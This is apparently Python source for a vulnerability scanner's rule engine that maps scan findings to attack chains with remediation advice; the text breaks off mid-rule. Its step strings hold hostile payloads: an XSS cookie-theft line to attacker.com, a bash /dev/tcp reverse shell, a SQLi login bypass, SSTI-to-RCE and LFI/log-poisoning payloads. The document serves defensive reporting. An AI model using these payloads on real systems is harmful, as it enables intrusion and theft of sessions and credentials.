"""
Attack Chain Engine — CyberScan v6
Pure in-memory heuristic rule engine. Zero I/O, zero network.
40+ rules covering: injection, recon, privilege escalation,
lateral movement, persistence, exfiltration, supply chain.
"""

SEV_ORDER = {"CRITICAL": 4, "HIGH": 3, "MEDIUM": 2, "LOW": 1, "INFO": 0}
SEV_COLOR = {
    "CRITICAL": "#ff2d55", "HIGH": "#ff6b35",
    "MEDIUM":   "#ffd60a", "LOW":  "#30d158", "INFO": "#0a84ff",
}
SEV_BG = {
    "CRITICAL": "rgba(255,45,85,0.10)",  "HIGH": "rgba(255,107,53,0.09)",
    "MEDIUM":   "rgba(255,214,10,0.07)", "LOW":  "rgba(48,209,88,0.06)",
    "INFO":     "rgba(10,132,255,0.06)",
}


# ─────────────────────────────────────────────────────────────────────────────
# CONTEXT BUILDER
# ─────────────────────────────────────────────────────────────────────────────
def _norm_vulns(vulnerability_results) -> list:
    out = []
    for v in (vulnerability_results or []):
        if isinstance(v, dict):
            out.append(v)
        elif isinstance(v, str):
            out.append({"vulnerability_type": v, "severity": "MEDIUM",
                        "parameter": "?", "payload": ""})
    return out


def build_context(scan_result: dict, sqli_result: dict = None, xss_result: dict = None) -> dict:
    ctx = {}
    ctx["url"]        = scan_result.get("url", "")
    ctx["scan_mode"]  = (scan_result.get("scan_mode") or "light").lower()
    ctx["risk"]       = (scan_result.get("risk") or "LOW").upper()
    ctx["https"]      = scan_result.get("https", "Not Enabled")
    ctx["waf_raw"]    = (scan_result.get("waf") or "").lower()
    ctx["open_ports"] = [str(p) for p in (scan_result.get("ports") or [])]
    ctx["subdomains"] = scan_result.get("subdomains") or []
    ctx["server"]     = (scan_result.get("server") or "").lower()
    ctx["technology"] = (scan_result.get("technology") or "").lower()
    ctx["tls"]        = (scan_result.get("tls") or "").lower()
    ctx["cms"]        = (scan_result.get("cms_info") or "").lower()
    ctx["auth_creds"] = scan_result.get("auth_creds") or []
    ctx["fuzzed_files"] = [str(f) for f in (scan_result.get("fuzzed_files") or [])]
    ctx["cve_data"]   = scan_result.get("cve_data") or {}
    ctx["cookies"]    = (scan_result.get("cookies_secure") or "").lower()
    ctx["sec_headers"]= scan_result.get("present_security_headers") or []
    ctx["headers_raw"]= scan_result.get("headers") or {}
    ctx["robots"]     = (scan_result.get("robots_txt") or "").lower()
    ctx["email_addrs"]= scan_result.get("emails") or []
    ctx["js_files"]   = scan_result.get("js_files") or []
    ctx["comments"]   = scan_result.get("html_comments") or []
    ctx["redirects"]  = scan_result.get("redirects") or []

    raw_vulns       = _norm_vulns(scan_result.get("vulnerability_results"))
    ctx["vulns"]    = raw_vulns
    ctx["vuln_count"]= len(raw_vulns)

    # WAF
    no_waf = {"none detected", "no waf", "not detected", "none", "unknown", ""}
    ctx["waf_present"]  = ctx["waf_raw"] not in no_waf and bool(ctx["waf_raw"])
    ctx["waf_bypassed"] = not ctx["waf_present"]

    # SQLi
    sqli_found, sqli_details = False, []
    if sqli_result:
        sqli_found   = bool(sqli_result.get("vulnerable") or sqli_result.get("found"))
        sqli_details = list(sqli_result.get("sqli_results") or [])
    for v in raw_vulns:
        vt = (v.get("vulnerability_type") or "").lower()
        if "sql" in vt or "sqli" in vt:
            sqli_found = True
            sqli_details.append(v)
    ctx["sqli"]         = sqli_found
    ctx["sqli_n"]       = len(sqli_details)
    ctx["sqli_details"] = sqli_details[:5]

    # XSS
    xss_found, xss_details = False, []
    if xss_result:
        xss_found   = bool(xss_result.get("vulnerable") or xss_result.get("found"))
        xss_details = list(xss_result.get("results") or [])
    for v in raw_vulns:
        vt = (v.get("vulnerability_type") or "").lower()
        if "xss" in vt or "cross-site" in vt or "script" in vt:
            xss_found = True
            if v not in xss_details:
                xss_details.append(v)
    ctx["xss"]         = xss_found
    ctx["xss_n"]       = len(xss_details)
    ctx["xss_details"] = xss_details[:5]

    # LFI / RCE / SSRF / XXE / IDOR / CMDi / Upload
    def _has_vuln(*keywords):
        return any(
            any(k in (v.get("vulnerability_type") or "").lower() for k in keywords)
            for v in raw_vulns
        )
    ctx["lfi"]    = _has_vuln("lfi", "local file", "path traversal", "directory traversal")
    ctx["rce"]    = _has_vuln("rce", "remote code", "command injection", "code execution")
    ctx["ssrf"]   = _has_vuln("ssrf", "server-side request")
    ctx["xxe"]    = _has_vuln("xxe", "xml external", "xml injection")
    ctx["idor"]   = _has_vuln("idor", "insecure direct object")
    ctx["cmdi"]   = _has_vuln("command injection", "cmdi", "os command")
    ctx["upload"] = _has_vuln("upload", "file upload", "unrestricted upload")
    ctx["open_redirect"] = _has_vuln("open redirect", "redirect")
    ctx["csrf"]   = _has_vuln("csrf", "cross-site request forgery")
    ctx["ssti"]   = _has_vuln("ssti", "server-side template", "template injection")
    ctx["deserialization"] = _has_vuln("deserialization", "insecure deserialization", "object injection")

    # Paths
    ctx["admin_paths"] = [f for f in ctx["fuzzed_files"]
        if any(k in f.lower() for k in ("admin","panel","dashboard","console","manager","phpmyadmin","cpanel","wp-admin","administrator"))]
    ctx["sensitive_paths"] = [f for f in ctx["fuzzed_files"]
        if any(k in f.lower() for k in (".env","config","backup",".git","secret","phpinfo","db.sql","web.config","settings.py","credentials","private","id_rsa"))]
    ctx["api_paths"] = [f for f in ctx["fuzzed_files"]
        if any(k in f.lower() for k in ("/api/","/v1/","/v2/","/graphql","/swagger","/openapi","/rest/"))]
    ctx["exposed_db_ports"] = [p for p in ctx["open_ports"]
        if any(p.startswith(str(dp)) for dp in (3306,5432,1433,27017,6379,9200,1521,5984,9042,7474))]
    ctx["exposed_svc_ports"] = [p for p in ctx["open_ports"]
        if any(p.startswith(str(dp)) for dp in (21,23,111,2049,6000,5900,5901,8080,8443,8888,9090))]

    # Risk indicators
    ctx["default_creds"] = bool(ctx["auth_creds"])
    ctx["no_https"]      = ctx["https"] not in ("Enabled", "Yes", "yes")
    ctx["weak_tls"]      = ctx["tls"] in ("tlsv1", "tlsv1.1", "sslv3", "sslv2", "")
    ctx["old_cms"]       = any(c in ctx["cms"] for c in ("wordpress","joomla","drupal","magento","prestashop","typo3","opencart"))
    ctx["cve_count"]     = (sum(len(v) if isinstance(v,list) else 1 for v in ctx["cve_data"].values())
                            if isinstance(ctx["cve_data"], dict) else len(ctx["cve_data"]))
    ctx["missing_headers"] = max(0, 7 - len(ctx["sec_headers"]))
    ctx["has_emails"]    = bool(ctx["email_addrs"])
    ctx["has_api"]       = bool(ctx["api_paths"])
    ctx["info_in_comments"] = len(ctx["comments"]) > 3
    ctx["has_js"]        = bool(ctx["js_files"])
    ctx["robots_exposes"]= any(k in ctx["robots"] for k in ("admin","backup","private","secret","internal","api","staging"))

    # Tech indicators
    ctx["is_php"]    = "php" in ctx["technology"] or "php" in ctx["server"]
    ctx["is_java"]   = any(k in ctx["technology"] for k in ("java","tomcat","spring","struts","jboss","weblogic"))
    ctx["is_node"]   = any(k in ctx["technology"] for k in ("node","express","next","nuxt"))
    ctx["is_python"] = any(k in ctx["technology"] for k in ("python","django","flask","fastapi"))
    ctx["is_iis"]    = "iis" in ctx["server"]
    ctx["is_nginx"]  = "nginx" in ctx["server"]
    ctx["is_apache"] = "apache" in ctx["server"]

    ssh_open  = any(p.startswith("22") for p in ctx["open_ports"])
    ftp_open  = any(p.startswith("21") for p in ctx["open_ports"])
    rdp_open  = any(p.startswith("3389") for p in ctx["open_ports"])
    telnet    = any(p.startswith("23") for p in ctx["open_ports"])
    smb_open  = any(p.startswith("445") or p.startswith("139") for p in ctx["open_ports"])
    smtp_open = any(p.startswith("25") or p.startswith("587") for p in ctx["open_ports"])
    dns_open  = any(p.startswith("53") for p in ctx["open_ports"])

    ctx["ssh_open"]   = ssh_open
    ctx["ftp_open"]   = ftp_open
    ctx["rdp_open"]   = rdp_open
    ctx["telnet_open"]= telnet
    ctx["smb_open"]   = smb_open
    ctx["smtp_open"]  = smtp_open
    ctx["dns_open"]   = dns_open

    return ctx


# ─────────────────────────────────────────────────────────────────────────────
# CHAIN MODEL
# ─────────────────────────────────────────────────────────────────────────────
class Chain:
    __slots__ = ("chain_id","name","severity","description","mitre",
                 "remediation","evidence","score_impact","steps")

    def __init__(self, chain_id, name, severity, description,
                 mitre="", remediation="", evidence=None, score_impact=0, steps=None):
        self.chain_id     = chain_id
        self.name         = name
        self.severity     = severity
        self.description  = description
        self.mitre        = mitre
        self.remediation  = remediation
        self.evidence     = evidence or []
        self.score_impact = score_impact
        self.steps        = steps or []

    def to_dict(self):
        return {
            "chain_id":    self.chain_id,
            "name":        self.name,
            "severity":    self.severity,
            "description": self.description,
            "mitre":       self.mitre,
            "remediation": self.remediation,
            "color":       SEV_COLOR.get(self.severity, "#636366"),
            "bg":          SEV_BG.get(self.severity, "rgba(0,0,0,0.3)"),
            "evidence":    self.evidence,
            "score_impact":self.score_impact,
            "steps":       self.steps,
        }


def _ev_sqli(ctx):
    return [
        f"SQLi: param={d.get('parameter','?')} db={d.get('db_type','?')} type={d.get('payload_type','?')} payload={str(d.get('payload',''))[:50]}"
        for d in ctx["sqli_details"] if isinstance(d, dict)
    ][:4]

def _ev_xss(ctx):
    return [
        f"XSS: param={d.get('parameter','?')} ctx={d.get('context','?')}"
        for d in ctx["xss_details"] if isinstance(d, dict)
    ][:4]


# ─────────────────────────────────────────────────────────────────────────────
# RULE ENGINE — 40+ rules
# ─────────────────────────────────────────────────────────────────────────────
def _evaluate(ctx: dict) -> list:
    chains = []
    seen   = set()

    def add(chain_id, name, sev, desc, mitre="", rem="", ev=None, si=0, steps=None):
        if chain_id not in seen:
            seen.add(chain_id)
            chains.append(Chain(chain_id, name, sev, desc, mitre, rem, ev or [], si, steps or []))

    # ═══════════════════════════════════════════════════════════════════
    # TIER 1 — CRITICAL KILL CHAINS
    # ═══════════════════════════════════════════════════════════════════

    # R01 — Ultimate kill chain: all preconditions met
    if ctx["waf_bypassed"] and ctx["sqli"] and ctx["admin_paths"] and ctx["default_creds"]:
        add("KC-001",
            "☠ ULTIMATE KILL CHAIN: No WAF + SQLi + Admin Panel + Weak Creds",
            "CRITICAL",
            "ALL exploitation preconditions met simultaneously. No WAF blocks requests, "
            "SQL injection bypasses authentication, an admin panel is exposed, and weak "
            "credentials are confirmed. Full application compromise is trivially achievable right now.",
            "MITRE ATT&CK Full Kill Chain: T1190→T1078→T1548→T1059",
            "EMERGENCY: Take the application offline. Engage incident response. "
            "Patch SQLi, rotate all credentials, add WAF, restrict admin panel to VPN.",
            _ev_sqli(ctx)[:2] + [f"Admin: {ctx['admin_paths'][0]}", "WAF: None", "Weak creds confirmed"],
            -60,
            ["1. Attacker discovers admin panel via fuzzing",
             "2. SQLi bypasses login: ' OR 1=1--",
             "3. No WAF to block payloads — clean path",
             "4. Weak creds provide fallback login",
             "5. Full admin access → DB dump, RCE, persistence"])

    # R02 — RCE confirmed
    if ctx["rce"]:
        add("RCE-001",
            "Remote Code Execution (RCE) Confirmed",
            "CRITICAL",
            "Remote code execution is confirmed. Attacker can run arbitrary OS commands "
            "on the server — installing backdoors, pivoting to internal network, "
            "exfiltrating all data, and achieving full system persistence.",
            "MITRE ATT&CK T1059, T1505.003",
            "Identify and patch the RCE vector immediately. Take the application offline. "
            "Audit server for webshells, unauthorized users, and cron jobs.",
            ["RCE confirmed via vulnerability scan"], -55,
            ["1. RCE payload executed on server",
             "2. Attacker uploads webshell for persistence",
             "3. Pivots to internal network",
             "4. Exfiltrates database + credentials"])

    # R03 — SQLi + RCE escalation
    if ctx["sqli"] and ctx["rce"]:
        add("KC-002",
            "SQLi + RCE: Database Dump + Shell Access Simultaneously",
            "CRITICAL",
            "Both SQLi and RCE are confirmed. Attacker can dump the entire database "
            "via SQL injection AND execute OS commands — enabling full server takeover, "
            "credential harvesting, and lateral movement.",
            "MITRE ATT&CK T1190 + T1059",
            "Emergency patch. Audit server for indicators of compromise immediately.",
            _ev_sqli(ctx)[:2] + ["RCE confirmed"], -55,
            ["1. SQLi extracts DB credentials and user data",
             "2. RCE plants webshell via file write",
             "3. Combined: full host + data compromise"])

    # R04 — SSTI (Server-Side Template Injection → RCE)
    if ctx["ssti"]:
        add("SSTI-001",
            "Server-Side Template Injection → Remote Code Execution Path",
            "CRITICAL",
            "Template injection confirmed. In most frameworks (Jinja2, Twig, FreeMarker, "
            "Velocity), SSTI leads directly to RCE via template sandbox escapes. "
            "Attacker can execute arbitrary code as the web application user.",
            "MITRE ATT&CK T1190, T1059.006",
            "Sanitise all template inputs. Use sandboxed template engines. "
            "Never render user-controlled strings as templates.",
            ["SSTI confirmed via vulnerability scan"], -50,
            ["1. Inject {{7*7}} or ${7*7} — if 49 returned, SSTI confirmed",
             "2. Escalate: {{''.__class__.__mro__[1].__subclasses__()}} (Jinja2)",
             "3. Execute OS commands via __import__('os').system()",
             "4. Full RCE achieved"])

    # R05 — Deserialization → RCE
    if ctx["deserialization"]:
        add("DESER-001",
            "Insecure Deserialization → Remote Code Execution",
            "CRITICAL",
            "Insecure deserialization detected. Attackers can craft malicious serialized "
            "objects to achieve RCE, privilege escalation, or denial of service. "
            "Java/PHP/Python deserialization bugs are consistently critical.",
            "MITRE ATT&CK T1190, T1059",
            "Never deserialize untrusted input. Use allowlists for deserializable classes. "
            "Implement integrity checks (HMAC) on serialized data.",
            ["Insecure deserialization detected"], -50,
            ["1. Attacker crafts malicious serialized payload (ysoserial / PHPGGC)",
             "2. Sends payload to deserialization endpoint",
             "3. Server deserializes → RCE as application user"])

    # R06 — SQLi confirmed (standalone)
    if ctx["sqli"]:
        add("SQL-001",
            f"SQL Injection Confirmed ({ctx['sqli_n']} endpoint{'s' if ctx['sqli_n']!=1 else ''})",
            "CRITICAL",
            "SQL injection confirmed. Attacker can dump the entire database, bypass "
            "authentication, modify or delete data, and potentially achieve RCE "
            "via INTO OUTFILE or xp_cmdshell.",
            "MITRE ATT&CK T1190",
            "Use parameterised queries / prepared statements exclusively. "
            "Apply DB least-privilege. Deploy WAF as secondary defence.",
            _ev_sqli(ctx), -35,
            ["1. Error-based or blind SQLi payload triggers DB error / delay",
             "2. UNION SELECT extracts schema from information_schema",
             "3. Credentials and PII extracted from target tables",
             "4. Escalate to OS via xp_cmdshell or INTO OUTFILE (if permitted)"])

    # R07 — No WAF + SQLi = unobstructed DB dump
    if ctx["sqli"] and ctx["waf_bypassed"]:
        add("DBX-001",
            "Unobstructed DB Extraction: No WAF + SQLi Active",
            "CRITICAL",
            "SQL injection active with NO WAF in place. Payloads reach the database "
            "engine unfiltered. Attacker has a clean, high-speed path to extract "
            "every database record and schema.",
            "MITRE ATT&CK T1190 + T1048",
            "Deploy WAF immediately. Parameterise ALL queries. Enable DB audit logging.",
            _ev_sqli(ctx) + ["WAF: None Detected"], -25,
            ["1. No WAF blocks automation tools (sqlmap, custom scripts)",
             "2. Full UNION / error / blind extraction with zero friction",
             "3. Entire DB exfiltrated without rate-limit or blocking"])

    # R08 — Exposed DB port + SQLi = double path to DB
    if ctx["sqli"] and ctx["exposed_db_ports"]:
        ports_str = ", ".join(ctx["exposed_db_ports"])
        add("DBX-002",
            f"Dual DB Access: SQLi + Exposed DB Port ({ports_str})",
            "CRITICAL",
            f"SQL injection confirmed AND DB port(s) {ports_str} are internet-exposed. "
            "Attacker has two independent paths to the database: HTTP-layer SQLi and "
            "direct DB connection. If SQLi reveals DB credentials, attacker connects directly.",
            "MITRE ATT&CK T1190 + T1078",
            "Close DB ports at firewall. Use VPN-only DB access. Patch SQLi immediately.",
            _ev_sqli(ctx) + [f"Exposed DB port: {p}" for p in ctx["exposed_db_ports"]], -30,
            ["1. SQLi leaks DB credentials via error messages or UNION SELECT",
             f"2. Attacker connects directly to port {ctx['exposed_db_ports'][0]} using leaked creds",
             "3. Full DB admin access without going through web layer"])

    # R09 — Sensitive file exposure
    if ctx["sensitive_paths"]:
        add("INFO-001",
            f"Sensitive File Exposure ({len(ctx['sensitive_paths'])} file{'s' if len(ctx['sensitive_paths'])!=1 else ''})",
            "CRITICAL",
            "Critical files (.env, .git, config, backup, private keys) are HTTP-accessible. "
            "These may contain DB credentials, API keys, private keys, or source code — "
            "enabling full system compromise from a single unauthenticated request.",
            "MITRE ATT&CK T1552.001, T1213",
            "Remove all sensitive files from web root. Block via server config. "
            "Rotate any exposed credentials and API keys immediately.",
            [f"Exposed: {f}" for f in ctx["sensitive_paths"][:4]], -30,
            ["1. HTTP GET to exposed .env / config / .git",
             "2. Extract DB credentials, API keys, secret keys",
             "3. Use credentials to access DB, cloud APIs, admin panels directly"])

    # R10 — Admin panel + SQLi → credential bypass
    if ctx["admin_paths"] and ctx["sqli"]:
        add("ATO-001",
            "Admin Panel + SQLi = Authentication Bypass / Account Takeover",
            "CRITICAL",
            "An admin panel is accessible AND SQL injection is confirmed. "
            "Attacker bypasses login with a single SQLi payload (' OR 1=1--) "
            "and gains unrestricted admin access with no credentials needed.",
            "MITRE ATT&CK T1190 + T1078",
            "Patch SQLi. Move admin panel behind VPN/IP whitelist. Enforce MFA.",
            [f"Admin: {p}" for p in ctx["admin_paths"][:2]] + _ev_sqli(ctx)[:1], -25,
            ["1. Locate admin panel via fuzzing or robots.txt",
             "2. Submit: username=' OR 1=1-- , password=anything",
             "3. SQLi bypasses authentication check",
             "4. Full admin dashboard access"])

    # R11 — Default creds + admin panel
    if ctx["default_creds"] and ctx["admin_paths"]:
        add("ATO-002",
            "Default Credentials + Admin Panel = Instant Account Takeover",
            "CRITICAL",
            "Weak/default credentials confirmed AND an admin panel is accessible. "
            "No exploit required — attacker simply logs in with found credentials.",
            "MITRE ATT&CK T1078.001",
            "Force credential rotation immediately. Implement MFA. Restrict admin to VPN.",
            [f"Cred: {str(c)[:60]}" for c in ctx["auth_creds"][:2]] +
            [f"Admin: {p}" for p in ctx["admin_paths"][:1]], -30,
            ["1. Credentials found via brute force, leaks, or default config",
             "2. Admin panel discovered via fuzzing or /robots.txt",
             "3. Direct login with weak credentials → full admin access"])

    # ═══════════════════════════════════════════════════════════════════
    # TIER 2 — HIGH SEVERITY CHAINS
    # ═══════════════════════════════════════════════════════════════════

    # R12 — XSS confirmed
    if ctx["xss"]:
        add("XSS-001",
            f"Reflected/Stored XSS Confirmed ({ctx['xss_n']} point{'s' if ctx['xss_n']!=1 else ''})",
            "HIGH",
            "Cross-Site Scripting injection confirmed. Attacker executes arbitrary "
            "JavaScript in victim browsers — stealing sessions, credentials, and cookies, "
            "performing CSRF, keylogging, or redirecting users to malware.",
            "MITRE ATT&CK T1059.007",
            "Encode all user output per context (HTML/JS/CSS/URL). Deploy CSP. "
            "Set HttpOnly + Secure + SameSite cookie flags.",
            _ev_xss(ctx), -25,
            ["1. Inject: <script>document.location='https://attacker.com/steal?c='+document.cookie</script>",
             "2. Victim visits page → cookie exfiltrated to attacker server",
             "3. Attacker uses stolen session token → authenticated as victim",
             "4. Escalate: keylogger, credential phishing via fake login form"])

    # R13 — Session hijack: XSS + insecure cookies
    if ctx["xss"] and ("no httponly" in ctx["cookies"] or "no secure" in ctx["cookies"]):
        add("SH-001",
            "Session Hijack: XSS + Insecure Cookie Flags (HttpOnly/Secure missing)",
            "HIGH",
            "XSS confirmed AND cookies lack HttpOnly/Secure flags. "
            "JavaScript can read session tokens directly via document.cookie "
            "and exfiltrate them over plain HTTP.",
            "MITRE ATT&CK T1539",
            "Set HttpOnly + Secure + SameSite=Strict on all session cookies. Patch XSS.",
            _ev_xss(ctx) + ["Cookie flags: missing HttpOnly/Secure"], -20,
            ["1. XSS payload runs in victim browser",
             "2. document.cookie accessible (no HttpOnly) → session token leaked",
             "3. Token sent over HTTP (no Secure flag) → interceptable",
             "4. Attacker replays token → full session hijack"])

    # R14 — XSS + CSRF bypass
    if ctx["xss"] and ctx["csrf"]:
        add("CSRF-001",
            "XSS + CSRF: State-Changing Actions on Behalf of Victim",
            "HIGH",
            "XSS and CSRF vulnerabilities coexist. Attacker uses XSS to bypass "
            "SameSite/CSRF token protections (since code runs same-origin) and "
            "perform privileged state-changing actions as the victim.",
            "MITRE ATT&CK T1059.007 + T1185",
            "Implement CSRF tokens. Enforce SameSite=Strict. Fix XSS.",
            _ev_xss(ctx) + ["CSRF vulnerability detected"], -20,
            ["1. XSS payload loads in victim browser (same origin)",
             "2. fetch() or XMLHttpRequest bypasses CSRF protections",
             "3. Forced actions: password change, fund transfer, settings modification"])

    # R15 — LFI → sensitive file read
    if ctx["lfi"]:
        add("LFI-001",
            "Local File Inclusion (LFI) → Credential Exposure",
            "HIGH",
            "Local File Inclusion confirmed. Attacker can read arbitrary server files — "
            "/etc/passwd, application config, SSH keys, DB credentials, and session data. "
            "On PHP, LFI can escalate to RCE via log poisoning.",
            "MITRE ATT&CK T1552.001, T1083",
            "Validate file paths with allowlists. Disable allow_url_include. "
            "Restrict readable paths via open_basedir (PHP).",
            ["LFI confirmed via vulnerability scan"], -30,
            ["1. Inject: ../../etc/passwd or ../../etc/shadow",
             "2. Read application config files → DB credentials exposed",
             "3. Escalate: poison /var/log/apache2/access.log with PHP → RCE",
             "4. Read /proc/self/environ → environment variable leakage"])

    # R16 — LFI + SQLi = full credential harvest
    if ctx["lfi"] and ctx["sqli"]:
        add("LFI-002",
            "LFI + SQLi: Dual Credential Harvest (Filesystem + Database)",
            "HIGH",
            "Both LFI and SQLi are confirmed. Attacker can extract credentials from "
            "the database via SQLi AND read config/credential files from the filesystem "
            "via LFI — exhaustive credential harvest from a single target.",
            "MITRE ATT&CK T1552.001 + T1190",
            "Patch both vulnerabilities independently. Input validation is required "
            "at every data entry point.",
            _ev_sqli(ctx)[:1] + ["LFI confirmed"], -25,
            ["1. SQLi: UNION SELECT user, password FROM users",
             "2. LFI: read /var/www/html/config.php → DB root credentials",
             "3. Combined: every credential on server + in DB exfiltrated"])

    # R17 — SSRF → internal network access
    if ctx["ssrf"]:
        add("SSRF-001",
            "Server-Side Request Forgery (SSRF) → Internal Network Pivot",
            "HIGH",
            "SSRF confirmed. Attacker can make the server issue HTTP requests to "
            "internal services — cloud metadata APIs (169.254.169.254), internal "
            "admin panels, databases, and microservices unreachable from the internet.",
            "MITRE ATT&CK T1090, T1552",
            "Validate and whitelist outbound request destinations. "
            "Block metadata endpoint access. Use network segmentation.",
            ["SSRF confirmed via vulnerability scan"], -30,
            ["1. SSRF payload: url=http://169.254.169.254/latest/meta-data/",
             "2. AWS/GCP metadata exposes IAM credentials, instance info",
             "3. Pivot to internal services: Redis (6379), Elasticsearch (9200), K8s API",
             "4. Escalate: cloud credential theft → full cloud account takeover"])

    # R18 — XXE → file read / SSRF
    if ctx["xxe"]:
        add("XXE-001",
            "XML External Entity (XXE) → File Read / SSRF",
            "HIGH",
            "XXE injection confirmed. Attacker can read local files, perform "
            "server-side request forgery, and potentially achieve RCE via "
            "blind XXE with out-of-band data exfiltration.",
            "MITRE ATT&CK T1190, T1552",
            "Disable external entity processing in XML parsers. Use JSON where possible. "
            "Implement XML schema validation.",
            ["XXE confirmed via vulnerability scan"], -30,
            ["1. Inject DOCTYPE with SYSTEM entity pointing to file:///etc/passwd",
             "2. Read sensitive server files via XML response",
             "3. Blind XXE: exfiltrate data via DNS/HTTP OOB channel",
             "4. Escalate to SSRF via http:// XXE entity"])

    # R19 — Command injection
    if ctx["cmdi"]:
        add("CMDI-001",
            "OS Command Injection → Direct Shell Access",
            "CRITICAL",
            "Command injection confirmed. Attacker executes arbitrary OS commands "
            "in the context of the web server process — gaining a pseudo-shell "
            "and path to full system compromise.",
            "MITRE ATT&CK T1059, T1190",
            "Never pass user input to OS commands. Use subprocess with argument lists. "
            "Apply strict input validation and run web server as low-privilege user.",
            ["Command injection confirmed via vulnerability scan"], -50,
            ["1. Inject: ; id , | whoami , `cat /etc/passwd`",
             "2. Confirm code execution via response",
             "3. Establish reverse shell: bash -i >& /dev/tcp/attacker/4444 0>&1",
             "4. Pivot: internal recon, credential theft, persistence"])

    # R20 — File upload → webshell
    if ctx["upload"]:
        add("UPL-001",
            "Unrestricted File Upload → Webshell / RCE",
            "HIGH",
            "File upload functionality allows uploading without adequate restriction. "
            "Attacker can upload PHP/JSP/ASP webshells to achieve persistent RCE "
            "and full server control.",
            "MITRE ATT&CK T1505.003",
            "Validate MIME type server-side (not client-side). Rename uploaded files. "
            "Store uploads outside web root. Block script execution in upload directories.",
            ["File upload vulnerability detected"], -30,
            ["1. Upload shell.php (or .phtml, .php5 if .php blocked)",
             "2. Navigate to /uploads/shell.php?cmd=id",
             "3. Execute OS commands via webshell",
             "4. Download reverse shell, establish persistent access"])

    # R21 — SSH brute force: open SSH + weak creds
    if ctx["ssh_open"] and ctx["default_creds"]:
        add("BF-001",
            "SSH Brute Force Ready: Port 22 Open + Weak Credentials Confirmed",
            "HIGH",
            "SSH port is internet-facing AND weak/default credentials were found. "
            "Attacker has a confirmed path to remote shell access on the server.",
            "MITRE ATT&CK T1110 + T1021.004",
            "Disable SSH password auth (use key pairs only). Implement fail2ban. "
            "Restrict port 22 to trusted IPs. Rotate all credentials.",
            ["Port 22 (SSH) open", "Weak credentials confirmed"], -30,
            ["1. SSH port 22 open to internet (confirmed)",
             "2. Weak credentials found: try on SSH directly",
             "3. If reused: hydra / medusa brute-force fallback",
             "4. Remote shell access → full server control"])

    # R22 — Telnet open
    if ctx["telnet_open"]:
        add("TELN-001",
            "Telnet (Port 23) Open: Cleartext Remote Access Protocol",
            "HIGH",
            "Telnet is active on port 23. All credentials and session data are "
            "transmitted in plaintext — capturable by any network observer. "
            "Telnet has no modern security controls.",
            "MITRE ATT&CK T1040, T1021",
            "Disable Telnet immediately. Replace with SSH. Block port 23 at firewall.",
            ["Telnet port 23 open"], -20,
            ["1. Network observer captures Telnet session (Wireshark / tcpdump)",
             "2. Extracts cleartext username + password",
             "3. Replays credentials for full access"])

    # R23 — FTP open + default creds
    if ctx["ftp_open"] and ctx["default_creds"]:
        add("FTP-001",
            "FTP (Port 21) + Weak Credentials: File System Access",
            "HIGH",
            "FTP is open AND weak credentials are confirmed. "
            "FTP transmits credentials in plaintext. Attacker can read, upload, "
            "and delete server files — enabling webshell deployment.",
            "MITRE ATT&CK T1021.007 + T1110",
            "Replace FTP with SFTP/FTPS. Enforce strong credentials. "
            "Restrict FTP to whitelisted IPs.",
            ["FTP port 21 open", "Weak credentials detected"], -25,
            ["1. Connect to FTP with weak credentials",
             "2. Browse web root directories",
             "3. Upload PHP webshell → RCE",
             "4. Alternatively: download config files + credentials"])

    # R24 — RDP open
    if ctx["rdp_open"]:
        add("RDP-001",
            "RDP (Port 3389) Exposed: Remote Desktop Attack Surface",
            "HIGH",
            "Remote Desktop Protocol is internet-facing on port 3389. "
            "RDP is a top brute-force and vulnerability exploitation target "
            "(BlueKeep CVE-2019-0708, DejaBlue, EternalBlue).",
            "MITRE ATT&CK T1021.001, T1110",
            "Block RDP from internet. Use VPN for RDP access. "
            "Enable NLA. Apply all Windows security patches.",
            ["RDP port 3389 exposed to internet"], -20,
            ["1. RDP exposed → brute-force or credential stuffing attack",
             "2. Or exploit known RDP CVEs (BlueKeep, EternalBlue)",
             "3. Full GUI access to Windows server",
             "4. Lateral movement to domain controller"])

    # R25 — SMB open
    if ctx["smb_open"]:
        add("SMB-001",
            "SMB (Port 445/139) Exposed: EternalBlue / Ransomware Risk",
            "HIGH",
            "SMB is internet-facing. SMB is the attack vector for EternalBlue "
            "(MS17-010, WannaCry, NotPetya), Pass-the-Hash, and ransomware propagation. "
            "Internet-exposed SMB is a critical misconfiguration.",
            "MITRE ATT&CK T1021.002, T1210",
            "Block SMB ports at perimeter firewall immediately. "
            "Apply MS17-010 patch. Disable SMBv1.",
            ["SMB port 445/139 exposed to internet"], -25,
            ["1. Scan for MS17-010 (EternalBlue) vulnerability",
             "2. Exploit → SYSTEM-level access on unpatched Windows",
             "3. Deploy ransomware or lateral movement to domain"])

    # R26 — Weak TLS + CVEs
    if ctx["weak_tls"] and ctx["cve_count"] > 0:
        add("TLS-001",
            f"Weak TLS ({ctx['tls'].upper() if ctx['tls'] else 'Unknown'}) + {ctx['cve_count']} Known CVEs",
            "HIGH",
            "Deprecated TLS version alongside known CVEs. POODLE/BEAST/DROWN attacks "
            "can decrypt intercepted traffic. CVEs may allow direct server exploitation.",
            "MITRE ATT&CK T1040",
            "Disable TLS 1.0/1.1. Enforce TLS 1.2+ with AEAD ciphers (AES-GCM). "
            "Apply all CVE patches.",
            [f"TLS: {ctx['tls']}", f"CVEs: {ctx['cve_count']}"], -20,
            ["1. Attacker positions as MitM (ARP spoof / evil WiFi)",
             "2. Downgrade attack forces TLS 1.0 / SSL 3.0",
             "3. POODLE/BEAST decrypts session data",
             "4. Session tokens, credentials, PII exposed"])

    # R27 — Vulnerable CMS + CVEs
    if ctx["old_cms"] and ctx["cve_count"] > 0:
        add("CVE-001",
            f"Vulnerable CMS ({ctx['cms'].title()}) with {ctx['cve_count']} CVE(s)",
            "HIGH",
            f"{ctx['cms'].title()} detected with {ctx['cve_count']} associated CVEs. "
            "CMS CVEs frequently enable unauthenticated RCE, privilege escalation, "
            "or mass data theft via known exploit chains.",
            "MITRE ATT&CK T1190",
            "Update CMS core and all plugins/themes. Disable unused plugins. "
            "Subscribe to CVE advisories. Enable auto-updates.",
            [f"CMS: {ctx['cms']}", f"CVEs: {ctx['cve_count']}"], -20,
            ["1. Identify CMS version via headers / readme / generator meta",
             "2. Search CVE database for matching exploits",
             "3. Run public exploit (Metasploit / ExploitDB)",
             "4. Gain admin or RCE"])

    # R28 — No HTTPS + active injections
    if ctx["no_https"] and (ctx["xss"] or ctx["sqli"]):
        inj = []
        if ctx["xss"]:  inj.append("XSS")
        if ctx["sqli"]: inj.append("SQLi")
        add("MIM-001",
            f"MitM + {'/'.join(inj)}: Traffic Interception + Active Exploit",
            "HIGH",
